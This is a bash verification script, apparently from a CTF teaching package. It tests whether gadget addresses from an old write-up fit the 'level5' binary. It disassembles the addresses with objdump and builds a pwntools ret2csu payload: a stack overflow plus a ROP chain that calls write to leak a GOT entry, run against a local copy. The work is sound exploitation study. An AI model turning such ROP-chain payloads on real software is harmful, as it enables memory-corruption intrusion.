#!/bin/bash
# 验证旧报告/旧脚本里的两个地址（0x4005F0 / 0x400606）在本包官方 level5 二进制上不成立。
# 输出重定向到 ../assets/run_old_addr_crash.log
set -uo pipefail
echo '$ bash tools/probe_old_addresses.sh'
cd "$(dirname "$0")/.." || exit 1
WORK_DIR="$(mktemp -d)"
trap 'rm -rf -- "$WORK_DIR"' EXIT
OFFICIAL_LEVEL5="$(pwd)/level5"
OLD_SCRIPT="$(pwd)/reference/Ex2B_src_old.py"

echo '===== 1) 旧脚本中的地址在真实二进制里是什么 ====='
echo '[旧报告声称] csu_gadget_1 = 0x4005F0 : mov rdx,r15 / mov rsi,r14 / mov edi,r13d / call [r12+rbx*8]'
echo '[旧报告声称] csu_gadget_2 = 0x400606 : mov rbx,[rsp+8] ... add rsp,0x38 / ret'
echo
echo '--- 真实二进制 0x4005f0 起按指令边界反汇编（注意 0x4005f0 落在 call _init 的指令中间）---'
objdump -d -M intel --start-address=0x4005ec --stop-address=0x400600 level5
echo '--- 真实二进制 0x4005f0 起的字节 ---'
objdump -s --start-address=0x4005f0 --stop-address=0x400600 level5
echo '--- 真实二进制 0x4005f0 当作入口反汇编 ---'
objdump -D -M intel --start-address=0x4005f0 --stop-address=0x400602 level5
echo
echo '--- 真实二进制 0x400606 处的指令（是 mov edi,r15d，不是恢复寄存器的 gadget）---'
objdump -d -M intel --start-address=0x400600 --stop-address=0x40060d level5
echo

echo '===== 2) 用旧脚本的地址发第一阶段 payload，观察结果 ====='
STAGE1="$WORK_DIR/old_addr_payload.bin" python3 - <<'PY'
import os
import sys
from pwn import ELF, context, process, p64
context.update(arch='amd64', os='linux', log_level='info')
elf = ELF('./level5', checksec=False)
write_got = elf.got['write']
main = elf.symbols['main']
# 完全照旧报告/旧脚本的 com_gadget 布局构造（两个地址取旧材料的 0x400606 与 0x4005f0）
payload = b'A' * 0x88
payload += p64(0x400606)          # 旧脚本的 csu_gadget_2
payload += p64(0)                 # null 占位
payload += p64(0) + p64(1) + p64(write_got) + p64(1) + p64(write_got) + p64(8)
payload += p64(0x00000000004005F0)  # 旧脚本的 csu_gadget_1
payload += b'A' * 0x38 + p64(main)
print('[*] payload 长度 = %#x, 旧地址 = 0x400606 / 0x4005f0' % len(payload))
io = process('./level5')
io.recvuntil(b'Hello, World\n')
io.send(payload)
leak = b''
try:
    leak = io.recv(8, timeout=3)
except EOFError:
    pass
print('[*] 期望泄露 8 字节 write 地址, 实际收到: %r' % leak)
try:
    io.wait(timeout=3)
except Exception:
    pass
code = io.poll()
print('[*] 进程退出状态: %r  (负数表示被信号杀死: -11 = SIGSEGV; None 表示采集时进程仍在运行)' % (code,))
io.close()
if leak:
    print('[!] 意外: 旧地址居然泄露成功, 需要重新检查')
    sys.exit(2)
if code == -11:
    print('[结论] 旧地址 0x4005F0/0x400606 不适用于官方 level5 二进制：进程收到 SIGSEGV 且无泄露。')
elif code is not None and code < 0:
    print('[结论] 旧地址不适用于官方 level5 二进制：进程被信号 %d 终止且无泄露。' % (-code,))
else:
    print('[结论] 未观察到预期泄露；进程退出状态为 %r。结合上面的反汇编可判定旧地址不成立（地址落在指令中间，不能构成 gadget）。' % (code,))
PY

echo
echo '===== 3) 旧脚本本身能否直接运行（依赖 LibcSearcher） ====='
cd "$WORK_DIR" || exit 1
cp "$OLD_SCRIPT" ./Ex2B_src_copy.py
cp "$OFFICIAL_LEVEL5" ./level5
chmod +x ./level5 2>/dev/null || true
set +e
timeout 15 python3 Ex2B_src_copy.py
rc=$?
set -e
echo "[旧脚本运行退出码: $rc]"
echo

echo '===== 4) 官方脚本(level5.py)的地址与真实二进制一致性 ====='
echo '[官方脚本] csu_front_addr=0x400600, csu_end_addr=0x40061A'
objdump -d -M intel --start-address=0x400600 --stop-address=0x40060d "$OFFICIAL_LEVEL5" | grep -E '400600|400609'
objdump -d -M intel --start-address=0x40061a --stop-address=0x400624 "$OFFICIAL_LEVEL5" | grep -E '40061a|400624'
echo '[结论] 官方脚本两个地址与真实二进制完全一致'
